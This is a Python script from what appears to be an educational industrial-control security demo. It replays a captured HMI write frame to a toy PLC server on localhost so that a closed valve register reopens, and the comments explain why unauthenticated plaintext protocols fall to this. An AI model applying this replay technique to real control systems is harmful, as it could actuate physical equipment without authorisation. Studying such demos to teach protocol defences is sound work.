# Replay attack on the unsecured protocol.
#
# The attacker never decodes, understands, or builds a message. It simply
# records one genuine frame and re-sends those exact bytes later. The PLC
# accepts the recording because the plaintext protocol carries no sense of time
# or novelty — every frame looks fresh forever (plc_server.py applies each WRITE
# unconditionally and remembers nothing).
#
#   1) capture:  the MITM proxy sniffs a real HMI WRITE -> captured_frame.bin
#   2) replay:   this script re-sends those 7 bytes to the PLC on a new socket
#
# Real-world analogy: recording the radio code that opens a garage door, then
# replaying it. The door has no way to tell a live press from a recording.
#
# Run order (the capture half first, then replay):
#   1) python plc_server.py 5021      # the real PLC
#   2) python mitm_attack.py          # proxy on 5020 -> 5021, writes the capture file
#   3) python hmi_client.py           # operator WRITE reg1=100 -> captured
#   4) python replay_attack.py 5021   # attacker replays the recording at the PLC

import socket
import sys

from protocol import (
    HOST,
    PORT,
    SIZE,
    FunctionCode,
    Message,
    decode_message,
    encode_message,
    recv_exactly,
)
from mitm_attack import CAPTURE_FILE

REGISTER = 1  # the register the demo narrates as a valve/pump


def send_frame(sock: socket.socket, raw: bytes) -> Message:
    """Send raw frame bytes and return the PLC's decoded reply."""
    sock.sendall(raw)
    reply = recv_exactly(sock, SIZE)
    if len(reply) < SIZE:
        raise ConnectionError("PLC closed connection / truncated reply")
    return decode_message(bytes(reply))


def read_register(sock: socket.socket, register: int) -> int:
    """READ one register and return its current value."""
    request = Message(transaction_id=0, function_code=FunctionCode.READ, register=register, value=0)
    return send_frame(sock, encode_message(request)).value


def main(port: int) -> None:
    # Load the recording captured by the proxy. To the attacker this is an
    # opaque blob — we never need to parse it to replay it.
    try:
        with open(CAPTURE_FILE, "rb") as f:
            captured = f.read()
    except FileNotFoundError:
        sys.exit(
            f"No {CAPTURE_FILE} found. Run the capture step first:\n"
            "  python plc_server.py 5021\n"
            "  python mitm_attack.py\n"
            "  python hmi_client.py"
        )

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.connect((HOST, port))
        print(f"Attacker connected to PLC {HOST}:{port}")

        print(f"  reg {REGISTER} before = {read_register(sock, REGISTER)}")

        # Stand-in for the operator returning the system to a safe state
        # (valve closed) some time after the original command.
        safe = Message(transaction_id=99, function_code=FunctionCode.WRITE, register=REGISTER, value=0)
        send_frame(sock, encode_message(safe))
        print(f"  operator closed valve: reg {REGISTER} = {read_register(sock, REGISTER)}")

        # Replay the recording verbatim. We decode it only to narrate what the
        # PLC is about to swallow — the attack itself needs no understanding.
        snooped = decode_message(captured)
        print(f"  replaying captured frame (WRITE reg {snooped.register} = {snooped.value}) ...")
        ack = send_frame(sock, captured)
        print(f"  PLC ack: {ack}")

        print(f"  reg {REGISTER} after  = {read_register(sock, REGISTER)}  <- valve reopened by a recording")


if __name__ == "__main__":
    # optional port override; the real PLC sits on 5021 behind the proxy
    main(int(sys.argv[1]) if len(sys.argv) > 1 else PORT)
